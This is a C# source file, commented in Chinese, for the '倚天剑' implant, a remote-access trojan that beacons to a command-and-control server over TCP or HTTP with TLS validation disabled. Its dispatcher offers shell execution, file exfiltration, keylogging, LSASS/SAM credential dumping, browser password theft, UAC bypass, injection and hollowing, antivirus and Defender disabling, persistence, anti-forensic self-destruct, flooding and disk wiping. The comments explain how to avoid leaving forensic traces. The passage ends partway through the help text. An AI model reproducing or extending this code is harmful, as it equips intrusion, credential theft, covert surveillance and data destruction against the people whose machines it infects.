// 倚天剑 C# 原生植入体：传输与执行主体。
//
// 体积：.NET Framework 4.0 自带 csc.exe 编译，产物 20~40KB，目标机只需
// .NET 2.0+（Win7 起预装），零安装依赖。
// 传输：TCP 长连接 + HTTP 轮询，与 Python 服务端共用握手/分帧/加密，
// 服务端不感知对端语言。
// 命令集与 agent.py 对齐，切换植入体类型不用改操作习惯。
// 语言版本：csc 4.0 只到 C# 5，禁用 async/await、字符串插值、nameof、
// 表达式体成员。

using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    // 配置类 Cfg 由 cs_builder.py 在编译前生成（YjConfig.cs），
    // 保证每个植入体把 host / 公钥 / build_id 等常量编译进 IL 常量池，
    // 而不是运行时从外部文件读取，少一个落盘文件就少一处取证线索。

    // ============================================================== 传输基类 ==
    public abstract class Transport
    {
        public string Name = "base";
        public SecureChannel Channel;
        public byte[] BuildId;
        public byte[] Psk;
        public string SessionId = "";

        public abstract void Connect();
        public abstract List<Dictionary<string, object>> Roundtrip(byte[] payload);
        public virtual void Close() { }

        protected void Init()
        {
            BuildId = Convert.FromBase64String(Cfg.BuildIdB64);
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Psk = Proto.DerivePsk(serverPub, Convert.FromBase64String(Cfg.BuildTokenB64));
        }

        protected SecureChannel DoHandshakeClient(byte[] serverPub, Func<byte[], byte[]> exchange)
        {
            // 带上主机指纹走 v3。服务端拿它区分同一个 NAT 后面的两台机器——
            // 握手阶段还没有任何别的信息可用（IP 撞、build_id 共用、
            // hostname 要等 REGISTER 才报）。
            byte[] p256 = null;
            if (!string.IsNullOrEmpty(Cfg.ServerP256PubB64))
                p256 = Convert.FromBase64String(Cfg.ServerP256PubB64);
            if (p256 != null)
            {
                object[] hs4 = Proto.ClientHelloV4(p256, BuildId, Util.HostUid());
                byte[] ack4;
                try { ack4 = exchange((byte[])hs4[0]); }
                catch { ((V4Crypto.P256KeyPair)hs4[1]).Dispose(); throw; }
                if (ack4 == null)
                {
                    ((V4Crypto.P256KeyPair)hs4[1]).Dispose();
                    throw new ProtocolException("握手无应答");
                }
                return Proto.ClientFinishV4(p256, (V4Crypto.P256KeyPair)hs4[1],
                                            (byte[])hs4[2], (byte[])hs4[3], ack4, Psk);
            }
            object[] hs = Proto.ClientHello(serverPub, BuildId, Util.HostUid());
            byte[] hello = (byte[])hs[0];
            byte[] ack = exchange(hello);
            if (ack == null) throw new ProtocolException("握手无应答");
            return Proto.ClientFinish(serverPub, (byte[])hs[1], (byte[])hs[2],
                                      (byte[])hs[3], ack, Psk, hello[2]);
        }

        protected static List<Dictionary<string, object>> DecodeFrames(byte[] blob, SecureChannel ch)
        {
            var outp = new List<Dictionary<string, object>>();
            if (blob == null || blob.Length == 0) return outp;
            var fr = new FrameReader();
            foreach (byte[] sealed_ in fr.Feed(blob))
            {
                byte[] pt = ch.Open(sealed_);
                if (pt == null) continue;
                try { outp.Add(Proto.ParseEnvelope(pt)); }
                catch (ProtocolException) { }
            }
            return outp;
        }
    }

    // ============================================================ TCP 传输 ==
    public class TcpTransport : Transport
    {
        public TcpClient Client;
        public NetworkStream Stream;
        readonly object _sendLock = new object();

        public TcpTransport() { Name = "tcp"; Init(); }

        public override void Connect()
        {
            Client = new TcpClient();
            Client.Connect(Cfg.Host, Cfg.Port);
            Stream = Client.GetStream();
            // 内核 keepalive：空闲 30 秒开始探测、每 5 秒一次、3 次无响应报错。
            //
            // Windows 默认空闲 2 小时才探测，对 C2 等于「链路早死了但 socket
            // 还挂在 ESTABLISHED」：Stream.Read 一直阻塞，读线程不退出，
            // SessionAlive 恒 true，PING 写进内核缓冲就算成功，本地看着正常、
            // 服务端早已判死。换网、NAT 表项老化、合盖唤醒全落进这个坑。
            // 用 SIO_KEEPALIVE_VALS(0x98000004) 改成上面的值，45 秒内
            // Read/Write 抛异常，读线程退出 → SessionAlive=false → 重连。
            try
            {
                Client.Client.SetSocketOption(SocketOptionLevel.Socket,
                                              SocketOptionName.KeepAlive, true);
                byte[] ka = new byte[12];
                BitConverter.GetBytes(1).CopyTo(ka, 0);        // onoff
                BitConverter.GetBytes(30000).CopyTo(ka, 4);    // 空闲 30s 起探
                BitConverter.GetBytes(5000).CopyTo(ka, 8);     // 每 5s 一次
                Client.Client.IOControl(unchecked((int)0x98000004), ka, null);
            }
            catch (Exception) { }
            // 读超时不能是 Infinite。
            //
            // keepalive 只在内核收到 RST 或探测无响应时才让 Read 抛异常。
            // 休眠（S3/S0ix）期间网卡下电、时钟冻结，唤醒后 NAT 表项已回收、
            // 对端不可达，家用路由器直接静默丢弃，内核既无 RST 也发不出探测包，
            // Read 永久阻塞。此时 SessionAlive 恒 true，TickCount 冻结导致
            // idle 永远是小的，表现是「睡醒之后永不上线」。
            // 有限超时到点抛 IOException，读线程退出、主循环重连。
            // 取值按心跳周期放大，正常空闲连接不会被误杀。
            int readTo = Math.Max(180, Math.Min(900, Cfg.Sleep * 3 + 60));
            Stream.ReadTimeout = readTo * 1000;
            Stream.WriteTimeout = 30000;
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Channel = DoHandshakeClient(serverPub, delegate (byte[] hello)
            {
                Stream.Write(hello, 0, hello.Length);
                Stream.Flush();
                return ReadExact(Proto.AckLenFor(hello[2]));
            });
        }

        byte[] ReadExact(int n)
        {
            byte[] buf = new byte[n];
            int got = 0;
            while (got < n)
            {
                int r = Stream.Read(buf, got, n - got);
                if (r <= 0) throw new ProtocolException("连接提前关闭");
                got += r;
            }
            return buf;
        }

        /// <summary>加密并写入一条信封。多线程安全。</summary>
        public void SendFrame(byte[] payload)
        {
            // 两个临界区必须分离，不能嵌套。
            //
            // Evasion2.Xz 在 sleep-mask 期间被持锁整个休眠期（分钟级）。
            // 网络写若也放在它里面：对端不读 → 发送缓冲满 → 本线程持 Xz 卡在
            // Stream.Write → 读线程要拿 Xz 才能 Open → 双向互等，会话僵死到
            // 写超时（30s）才恢复，表现是「每隔一阵子卡半分钟」。
            // 顺序：先在 Xz 内完成加密（密钥可能是明文也可能是密文，必须与
            // 掩码互斥），拿到密文立刻释放 Xz，再在 _sendLock 内做可能阻塞的
            // 网络写。Channel.Seal 内部自带串行锁，负责 TxSeq 不重复。
            byte[] blob;
            lock (Evasion2.Xz)
            {
                blob = Channel.Seal(payload);
            }
            lock (_sendLock)
            {
                Stream.Write(blob, 0, blob.Length);
                Stream.Flush();
            }
        }

        public override List<Dictionary<string, object>> Roundtrip(byte[] payload)
        {
            SendFrame(payload);
            return new List<Dictionary<string, object>>();
        }

        /// <summary>阻塞读循环，每条信封回调一次。返回即表示连接断开。</summary>
        public void ReadLoop(Action<Dictionary<string, object>> onEnv)
        {
            var fr = new FrameReader();
            byte[] buf = new byte[65536];
            while (true)
            {
                int n;
                try { n = Stream.Read(buf, 0, buf.Length); }
                catch (Exception ex)
                {
                    // 读异常必须留痕：读超时 / 对端 RST / 本地 socket 被别的线程
                    // Close 掉，这三种情况在日志里必须能区分开，否则「掉线」
                    // 永远只能靠猜。
                    Agent.Log("read: " + ex.GetType().Name + ": " + ex.Message);
                    return;
                }
                if (n <= 0) { Agent.Log("read: 对端关闭连接 (n=0)"); return; }
                byte[] chunk = new byte[n];
                Buffer.BlockCopy(buf, 0, chunk, 0, n);
                List<byte[]> frames;
                try { frames = fr.Feed(chunk); }
                catch (ProtocolException ex) { Agent.Log("frame: " + ex.Message); return; }
                foreach (byte[] sealed_ in frames)
                {
                    byte[] pt;
                    // 与 sleep mask 互斥：掩码期间密钥不可用。
                    //
                    // Open 必须单独 try。裸露在 foreach 里时，任何一次解密异常
                    // （密钥被掩码写坏、Nonce 参数异常）都会掀掉整个读循环，
                    // 线程静默死亡、会话不恢复。单帧解不开只丢这一帧。
                    try
                    {
                        lock (Evasion2.Xz) { pt = Channel.Open(sealed_); }
                    }
                    catch (Exception ex)
                    {
                        Agent.Log("open: " + ex.GetType().Name + ": " + ex.Message);
                        continue;
                    }
                    if (pt == null) continue;
                    Dictionary<string, object> env;
                    try { env = Proto.ParseEnvelope(pt); }
                    catch (ProtocolException) { continue; }
                    try { onEnv(env); }
                    catch (Exception ex)
                    {
                        Agent.Log("env: " + ex.GetType().Name + ": " + ex.Message);
                    }
                }
            }
        }

        public override void Close()
        {
            try { if (Stream != null) Stream.Close(); } catch (Exception) { }
            try { if (Client != null) Client.Close(); } catch (Exception) { }
        }
    }

    // =========================================================== HTTP 传输 ==
    public class HttpTransport : Transport
    {
        string _scheme;
        string _base;

        public HttpTransport() { Name = "http"; Init(); }

        public override void Connect()
        {
            _scheme = Cfg.Transport_ == "https" ? "https" : "http";
            _base = _scheme + "://" + Cfg.Host + ":" + Cfg.Port;
            byte[] serverPub = Convert.FromBase64String(Cfg.ServerPubB64);
            Channel = DoHandshakeClient(serverPub, delegate (byte[] hello)
            {
                byte[] ack;
                int st = Post("/__yj_hs", hello, null, out ack);
                if (st != 200) throw new ProtocolException("握手 HTTP " + st);
                return ack;
            });
            SessionId = Proto.SessionIdFor(BuildId);
        }

        int Post(string path, byte[] body, string sessionHeader, out byte[] resp)
        {
            resp = null;
            try
            {
                ServicePointManager.ServerCertificateValidationCallback =
                    delegate { return true; };
                ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12;

                var req = (HttpWebRequest)WebRequest.Create(_base + path);
                req.Method = "POST";
                req.ContentType = "application/octet-stream";
                req.UserAgent = Cfg.UserAgent;
                // 超时按载荷大小分档。小包短超时，避免心跳被拖住。
                //
                // HTTP 轨的 download / grab / screenshot 都走这条通道：
                // 32MB 在 1Mbps 上行要 4 分钟以上，固定 20s 必超时；而 Post
                // 超时只返回状态码 0、resp 为 null，Roundtrip 静默返回空表，
                // 操作员看到「任务成功但文件 0 字节」，无任何报错。
                int timeout = 20000;
                int bodyLen = (body == null) ? 0 : body.Length;
                if (bodyLen > 8 * 1024 * 1024) timeout = 600000;
                else if (bodyLen > 1024 * 1024) timeout = 240000;
                else if (bodyLen > 128 * 1024) timeout = 60000;
                req.Timeout = timeout;
                req.ReadWriteTimeout = timeout;
                req.KeepAlive = false;
                if (sessionHeader != null) req.Headers["X-Yj-Session"] = sessionHeader;
                if (body != null)
                {
                    req.ContentLength = body.Length;
                    using (var s = req.GetRequestStream()) s.Write(body, 0, body.Length);
                }
                else
                {
                    req.ContentLength = 0;
                }
                using (var r = (HttpWebResponse)req.GetResponse())
                {
                    using (var ms = new MemoryStream())
                    {
                        using (var rs = r.GetResponseStream()) rs.CopyTo(ms);
                        resp = ms.ToArray();
                    }
                    return (int)r.StatusCode;
                }
            }
            catch (WebException wex)
            {
                var hr = wex.Response as HttpWebResponse;
                return hr == null ? 0 : (int)hr.StatusCode;
            }
            catch (Exception)
            {
                return 0;
            }
        }

        public override List<Dictionary<string, object>> Roundtrip(byte[] payload)
        {
            // 与 sleep mask 互斥，且与 TCP 侧保持一致。
            //
            // SOCKS 流转发会为每条连接新建线程、经 SendStream 并发调
            // Roundtrip。掩码期间密钥是密文，Seal 出来的是乱码帧，对端一律
            // 解不开，表现为「睡眠之后流突然不通」。Channel 内部已保证序号
            // 串行，这里只需不与掩码窗口重叠。
            //
            // 但不能死等：mask 期间 Xl 持锁整个休眠期（默认 60 秒，可任意大）。
            // beacon 靠轮询存活，服务端会按超时回收会话，阻塞整段休眠会拿到
            // 非 200、返回空表，操作员看到「执行 mask 后会话掉线」。
            // 用 TryEnter 带超时：拿不到就本轮不发、返回空表，进下一轮。
            byte[] blob = null;
            if (!Monitor.TryEnter(Evasion2.Xz, 5000))
                return new List<Dictionary<string, object>>();
            try { blob = Channel.Seal(payload); }
            finally { Monitor.Exit(Evasion2.Xz); }

            byte[] data;
            int st = Post(Cfg.UriPoll, blob, SessionId, out data);
            if (st != 200) return new List<Dictionary<string, object>>();
            List<Dictionary<string, object>> outp;
            if (!Monitor.TryEnter(Evasion2.Xz, 5000))
                return new List<Dictionary<string, object>>();
            try { outp = DecodeFrames(data, Channel); }
            finally { Monitor.Exit(Evasion2.Xz); }
            return outp;
        }
    }

    // ============================================================== 工具函数 ==
    public static class Util
    {
        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        static extern uint GetDriveType(string root);

        public static string UserName()
        {
            try { return Environment.UserDomainName + "\\" + Environment.UserName; }
            catch (Exception) { return Environment.UserName; }
        }

        static byte[] _hostUid;

        /// <summary>
        /// 这台机器的指纹，16 字节，握手 HELLO 里带上，用来和同一个 NAT
        /// 后面的另一台机器区分开。
        ///
        /// 为什么需要：会话键是 build_id 派生的，同一份载荷投到两台机器上
        /// 算出来一模一样。两台机器若在同一个 NAT 出口后面（同一个办公室、
        /// 同一个 4G 基站），连来源 IP 都一样，服务端只能把它们并成一条
        /// 会话，然后两台来回抢通道，面板上永远只剩一台。
        ///
        /// 原料选 MachineGuid：装机时由内核生成、只读、每台机器唯一，
        /// 读它不落盘不留痕（HKLM 下早就有的键，不是我们新建的）。
        /// 拌上当前用户 SID：同一台机器上管理员跑的和普通用户跑的是两个
        /// 独立会话，不拌的话两者撞成一条，命令结果串台。
        ///
        /// 结果缓存：每次重连都要算，注册表读一次就够，运行期不会变。
        /// </summary>
        public static byte[] HostUid()
        {
            if (_hostUid != null) return _hostUid;
            byte[] raw = null;
            try
            {
                using (var k = Microsoft.Win32.RegistryKey.OpenBaseKey(
                           Microsoft.Win32.RegistryHive.LocalMachine,
                           Microsoft.Win32.RegistryView.Registry64)
                       .OpenSubKey(@"SOFTWARE\Microsoft\Cryptography", false))
                {
                    if (k != null)
                    {
                        object v = k.GetValue("MachineGuid");
                        if (v != null) raw = Encoding.UTF8.GetBytes(v.ToString());
                    }
                }
            }
            catch (Exception) { }
            if (raw == null || raw.Length == 0)
            {
                // 注册表被裁过（某些精简版镜像）就退到网卡 MAC。
                // MAC 能被改、虚拟机能克隆，但比「没有」强：至少同机重启一致。
                try
                {
                    foreach (var ni in System.Net.NetworkInformation.NetworkInterface.GetAllNetworkInterfaces())
                    {
                        var mac = ni.GetPhysicalAddress();
                        if (mac != null && mac.GetAddressBytes().Length == 6)
                        {
                            raw = Encoding.UTF8.GetBytes("mac:" + mac.ToString());
                            break;
                        }
                    }
                }
                catch (Exception) { }
            }
            byte[] sid = Encoding.UTF8.GetBytes(UserSid());
            if (raw == null) raw = new byte[0];
            byte[] h = Crypt.Sha256(Crypt.Cat(ProtoGen.HOST_UID_PREFIX,
                                              new byte[] { (byte)'|' },
                                              raw, Encoding.UTF8.GetBytes("|"), sid));
            var uid = new byte[16];
            Array.Copy(h, uid, 16);
            _hostUid = uid;
            return uid;
        }

        /// <summary>当前进程用户的 SID 字符串，拿不到就返回用户名。</summary>
        public static string UserSid()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                if (id != null && id.User != null) return id.User.Value;
            }
            catch (Exception) { }
            return UserName();
        }

        /// <summary>HostUid 的 hex 形式，进 REGISTER 包用。</summary>
        public static string HostUidHex()
        {
            byte[] u = HostUid();
            var sb = new StringBuilder(32);
            for (int i = 0; i < u.Length; i++) sb.Append(u[i].ToString("x2"));
            return sb.ToString();
        }

        public static string PrimaryIp()
        {
            try
            {
                using (var s = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, 0))
                {
                    s.Connect("8.8.8.8", 65530);
                    return ((IPEndPoint)s.LocalEndPoint).Address.ToString();
                }
            }
            catch (Exception) { return ""; }
        }

        public static bool IsAdmin()
        {
            // 不抛异常、不弹 UAC：只读当前令牌的提权状态。
            // 用于 persist 的 auto 择优，有管理员就上计划任务，没有就退 HKCU\Run。
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var p = new System.Security.Principal.WindowsPrincipal(id);
                return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch (Exception) { return false; }
        }

        public static string RunCapture(string exe, string args, int timeoutMs)
        {
            try
            {
                var psi = new ProcessStartInfo(exe, args);
                psi.UseShellExecute = false;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.CreateNoWindow = true;
                psi.StandardOutputEncoding = Encoding.GetEncoding(936);
                psi.StandardErrorEncoding = Encoding.GetEncoding(936);
                using (var p = Process.Start(psi))
                {
                    // 两个管道必须并发读。
                    //
                    // 先 ReadToEnd(stdout) 再 ReadToEnd(stderr) 会互等：子进程
                    // 写满 64KB 的 stderr 缓冲后阻塞在自己的写操作上，父进程正
                    // 等 stdout 的 EOF，命令永久挂死。而且 WaitForExit(timeout)
                    // 在 ReadToEnd 之后，根本走不到，超时保护形同虚设。
                    // 典型受害者：编译器警告、git 进度输出、往 stderr 刷日志。
                    string o = "", e = "";
                    var to = Evasion.Bg(delegate () { try { o = p.StandardOutput.ReadToEnd(); } catch (Exception) { } }, "yj-o");
                    var te = Evasion.Bg(delegate () { try { e = p.StandardError.ReadToEnd(); } catch (Exception) { } }, "yj-e");
                    to.Start(); te.Start();

                    bool exited = p.WaitForExit(timeoutMs);
                    if (!exited)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        // 杀完再等一小会儿，让两个读线程收尾
                        try { p.WaitForExit(2000); } catch (Exception) { }
                    }
                    // 进程已退出，管道会关闭，读线程随即结束；给它们一点时间
                    to.Join(3000); te.Join(3000);
                    if (!exited) return (o + e) + "\n[命令超时，已强制结束]";
                    return o + e;
                }
            }
            catch (Exception ex) { return "执行失败: " + ex.Message; }
        }

        public static List<string> RemovableRoots()
        {
            var list = new List<string>();
            try
            {
                foreach (string d in Directory.GetLogicalDrives())
                {
                    try { if (GetDriveType(d) == 2) list.Add(d); }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return list;
        }

        public static string SelfPath()
        {
            // 内存加载（Assembly.Load）的程序集没有磁盘位置，Location 返回空串
            // 而不是抛异常，加壳后整个植入体就是这种形态，所以必须先判空。
            // 否则 hide / persist / selfdestruct 全部拿到 "" 静默失效。
            try
            {
                string loc = System.Reflection.Assembly.GetExecutingAssembly().Location;
                if (!string.IsNullOrEmpty(loc) && loc.Length > 0) return loc;
            }
            catch (Exception) { }
            try { return Process.GetCurrentProcess().MainModule.FileName; }
            catch (Exception) { return ""; }
        }

        /// <summary>单实例互斥体名。由 build_id 派生，形似 GUID，不带家族前缀。</summary>
        public static string MutexName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("m" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 16; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 12);
            }
            catch (Exception) { return "m" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        /// <summary>看门狗互斥体名：保证同一 build 只有一个看门狗在跑。</summary>
        public static string WdMutexName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("w" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 12; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return "Local\\" + g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 4);
            }
            catch (Exception) { return "Local\\w" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        /// <summary>看门狗停止信号名。kill / selfdestruct 用它让看门狗别再拉起主进程。</summary>
        public static string WdStopName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("s" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 12; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return "Local\\" + g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 4);
            }
            catch (Exception) { return "Local\\s" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        public static string JsonEscape(string s)
        {
            if (s == null) return "";
            var sb = new StringBuilder();
            foreach (char c in s)
            {
                switch (c)
                {
                    case '"': sb.Append("\\\""); break;
                    case '\\': sb.Append("\\\\"); break;
                    case '\n': sb.Append("\\n"); break;
                    case '\r': sb.Append("\\r"); break;
                    case '\t': sb.Append("\\t"); break;
                    default:
                        if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
                        else sb.Append(c);
                        break;
                }
            }
            return sb.ToString();
        }

        public static string Hex(byte[] b)
        {
            var sb = new StringBuilder(b.Length * 2);
            foreach (byte x in b) sb.Append(x.ToString("x2"));
            return sb.ToString();
        }
    }

    // ============================================================== 执行器 ==
    public class Executor
    {
        public string Cwd = Environment.CurrentDirectory;
        // 流的权威登记表在 Agent 的 StreamSlot 里，这里不放第二份。
        // 裸 Dictionary 被多线程无锁读写会让内部桶链断裂，出现死循环或
        // IndexOutOfRangeException，表现为 CPU 100% 卡死或流功能随机失效。
        // 指回宿主 Agent：sleep 命令要改运行中的轮询间隔，字段在实例上。
        public Agent Owner;

        // 传输层失败标志：emit 发送失败时置位，长循环类命令（download /
        // cat / shell 流式回传）据此提前退出，不再往断掉的通道里灌数据。
        // 每条任务开始时由 ExecTask 清零，任务内单线程读写，无需加锁。
        public bool emitFailed = false;

        // emit 签名与 Python 版一致: (data, eof, status)
        public delegate void EmitFn(byte[] data, bool eof, int status);

        static byte[] Utf8(string s) { return Encoding.UTF8.GetBytes(s); }

        static object Arg(Dictionary<string, object> a, string k, object dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v;
            return dflt;
        }

        static string SArg(Dictionary<string, object> a, string k, string dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            return v.ToString();
        }

        static int IArg(Dictionary<string, object> a, string k, int dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            try { return Convert.ToInt32(v); } catch (Exception) { return dflt; }
        }

        static bool BArg(Dictionary<string, object> a, string k, bool dflt)
        {
            object v = Arg(a, k, null);
            if (v == null) return dflt;
            try { return Convert.ToBoolean(v); } catch (Exception) { return dflt; }
        }

        public void Run(string cmd, Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                switch (cmd)
                {
                    case "shell": CmdShell(args, emit); return;
                    case "ls": CmdLs(args, emit); return;
                    case "cd": CmdCd(args, emit); return;
                    case "pwd": emit(Utf8(Cwd), true, 0); return;
                    case "cat": CmdCat(args, emit); return;
                    case "download": CmdDownload(args, emit); return;
                    case "grab": Recon.Grab(Cwd, args, emit); return;
                    case "collect": Recon.Collect(Cwd, args, emit); return;
                    case "upload": CmdUpload(args, emit); return;
                    case "rm": CmdRm(args, emit); return;
                    case "mkdir": CmdMkdir(args, emit); return;
                    case "ps": CmdPs(args, emit); return;
                    case "sysinfo": CmdSysinfo(args, emit); return;
                    case "env": CmdEnv(args, emit); return;
                    case "persist": CmdPersist(args, emit); return;
                    case "evtpersist": Persist2.Cmd(args, emit); return;
                    case "unpersist": CmdUnpersist(args, emit); return;
                    case "hide": CmdHide(args, emit); return;
                    case "usb": CmdUsb(args, emit); return;
                    case "packinfo": CmdPackinfo(args, emit); return;
                    case "sleep": CmdSleep(args, emit); return;
                    case "screenshot": CmdScreenshot(args, emit); return;
                    // ---- 对抗层 ----
                    case "evasion": Evasion.CmdE1(Cwd, args, emit); return;
                    case "amsi": Evasion.CmdG1(Cwd, args, emit); return;
                    case "unhook": Evasion.CmdE2(Cwd, args, emit); return;
                    case "blockdlls": Evasion.CmdE3(Cwd, args, emit); return;
                    case "antidump": Evasion.CmdE4(Cwd, args, emit); return;
                    // ---- 对抗层第二批 ----
                    // clean（痕迹清理）已从命令表移除，与 forensic 同理：
                    // 它现在只在 selfdestruct 与 AutoOps 内部执行。
                    case "sticky": Evasion2.Xc(Cwd, args, emit); return;
                    case "wmipersist": Evasion2.Xd(Cwd, args, emit); return;
                    case "asetup": Evasion2.Xe(Cwd, args, emit); return;
                    case "fodhelper": Evasion2.Xf(Cwd, args, emit); return;
                    case "comhijack": Evasion2.Xg(Cwd, args, emit); return;
                    case "selfdel": Evasion2.Xh(Cwd, args, emit); return;
                    case "inject": Evasion2.Xi(Cwd, args, emit); return;
                    case "ppid": Evasion2.Xj(Cwd, args, emit); return;
                    case "masq": Evasion2.Xk(Cwd, args, emit); return;
                    case "mask": Evasion2.X6(Cwd, args, emit); return;
                    case "hv": Evasion2.X7(Cwd, args, emit); return;
                    case "hwbp": Evasion2.X8(Cwd, args, emit); return;
                    case "windbg": Evasion2.X9(Cwd, args, emit); return;
                    case "vs": Evasion2.XA(Cwd, args, emit); return;
                    // ---- 对抗层第三批 ----
                    case "etwall": CmdEtwAll(emit); return;
                    case "pebmask": CmdPebMask(args, emit); return;
                    case "memhide": MemHide.Cmd(args, emit); return;
                    case "loot": Post.Cmd(args, emit); return;
                    case "syscall": Spoof.Cmd(args, emit); return;
                    case "kernel": Kernel.Cmd(args, emit); return;
                    case "lsassdump": CmdLsassDump(args, emit); return;
                    case "samdump": CmdSamDump(args, emit); return;
                    case "wdigest": CmdWdigest(args, emit); return;
                    case "keylog": CmdKeylog(args, emit); return;
                    case "clipmon": CmdClipMon(args, emit); return;
                    case "adduser": CmdAddUser(args, emit); return;
                    case "rmusr": CmdDelUser(args, emit); return;
                    case "rdp": CmdRdp(args, emit); return;
                    case "stealtoken": CmdStealToken(args, emit); return;
                    case "privs": CmdPrivs(emit); return;
                    case "avscan": CmdAvScan(emit); return;
                    case "avkill": CmdAvKill(args, emit); return;
                    case "defenderkill": CmdDefenderKill(args, emit); return;
                    // ---- 对抗层第四批 ----
                    case "pslog": CmdY1(args, emit); return;
                    case "amsiprov": CmdY2(args, emit); return;
                    case "apc": CmdY3(args, emit); return;
                    // forensic（反取证）已从命令表移除：
                    // 它现在只作为 selfdestruct 与 AutoOps 的内部步骤执行，
                    // 操作员不再能单独下发，少一条可被审计的显式清痕迹动作。
                    case "fw": CmdY5(args, emit); return;
                    // ---- 对抗层第五批：内存执行 / 镂空 / 无文件 PS / 浏览器密码 ----
                    case "memexec": CmdZ1(args, emit); return;
                    case "hollow": CmdZ2(args, emit); return;
                    case "psh": CmdZ3(args, emit); return;
                    case "browserpass": CmdZ4(args, emit); return;
                    case "scrun": CmdZ5(args, emit); return;
                    case "help": emit(Utf8(HelpText), true, 0); return;
                    case "kill": Program.DisarmWatchdog(); emit(Utf8("bye"), true, 0); Environment.Exit(0); return;
                    case "selfdestruct": CmdSelfDestruct(args, emit); return;
                    // ---- 能力包命令（编进产物，不依赖运行时注入）----
                    case "extend": emit(Utf8(Packs.Describe()), true, 0); return;
                    case "portscan": Packs.PortScan(Cwd, args, emit); return;
                    case "arp": Packs.Arp(Cwd, args, emit); return;
                    case "netstat": Packs.Netstat(Cwd, args, emit); return;
                    case "route": Packs.Route(Cwd, args, emit); return;
                    case "wifi": Packs.Wifi(Cwd, args, emit); return;
                    case "cmdkey": Packs.Cmdkey(Cwd, args, emit); return;
                    case "browser": Packs.Browser(Cwd, args, emit); return;
                    case "av": Packs.Av(Cwd, args, emit); return;
                    case "firewall": Packs.Firewall(Cwd, args, emit); return;
                    case "defender": Packs.Defender(Cwd, args, emit); return;
                    case "exclude": Packs.Exclude(Cwd, args, emit); return;
                    case "msgbox": Packs.Msgbox(Cwd, args, emit); return;
                    case "open": Packs.Open(Cwd, args, emit); return;
                    case "wallpaper": Packs.Wallpaper(Cwd, args, emit); return;
                    case "lan": Packs.Lan(Cwd, args, emit); return;
                    case "smb": Packs.Smb(Cwd, args, emit); return;
                    case "regread": Packs.RegRead(Cwd, args, emit); return;
                    case "regwrite": Packs.RegWrite(Cwd, args, emit); return;
                    case "regdel": Packs.RegDel(Cwd, args, emit); return;
                    // ---- 压测与破坏性载荷（独立文件 YjStress.cs）----
                    case "flood": Stress.Flood(Cwd, args, emit); return;
                    case "wipe": Stress.Wipe(Cwd, args, emit); return;
                    default:
                        emit(Utf8("未知命令: " + cmd +
                                  "（输入 help 查看全部命令；C# 轨能力已全部内置，无需下发能力包）"), true, 3);
                        return;
                }
            }
            catch (Exception ex)
            {
                try { emit(Utf8("错误: " + ex.GetType().Name + ": " + ex.Message), true, 3); }
                catch (Exception) { }
            }
        }

        public const string HelpText =
            "倚天剑 C# 原生植入体 · 命令参考\n" +
            "============================================================\n" +
            "基本操作\n" +
            "  sysinfo | ps | env | pwd            主机 / 进程 / 环境 / 当前目录\n" +
            "  ls   path=<目录>        列目录\n" +
            "  cd   path=<目录>        切换目录\n" +
            "  cat  path=<文件>        读文件\n" +
            "  download path=<文件>    下载到服务端 loot\n" +
            "  grab patterns=<glob> [root=<目录>] [max_mb=50] [depth=6]\n" +
            "                          按通配符批量打包成 zip 并回传\n" +
            "  upload path=<目标> data=<内容>      上传文件\n" +
            "  rm   path=<路径>        删除\n" +
            "  mkdir path=<目录>       建目录\n" +
            "  shell cmd=\"<命令行>\" [timeout=]    执行命令（流式回传）\n" +
            "  screenshot [screen=<序号>]          截屏（返回 PNG 二进制）\n" +
            "  sleep [sleep=<秒>] [jitter=<0-99>]  查看 / 动态调整轮询间隔\n" +
            "  usb  poll=<秒>          U 盘插入监控，自动投放\n" +
            "  packinfo                构建信息\n" +
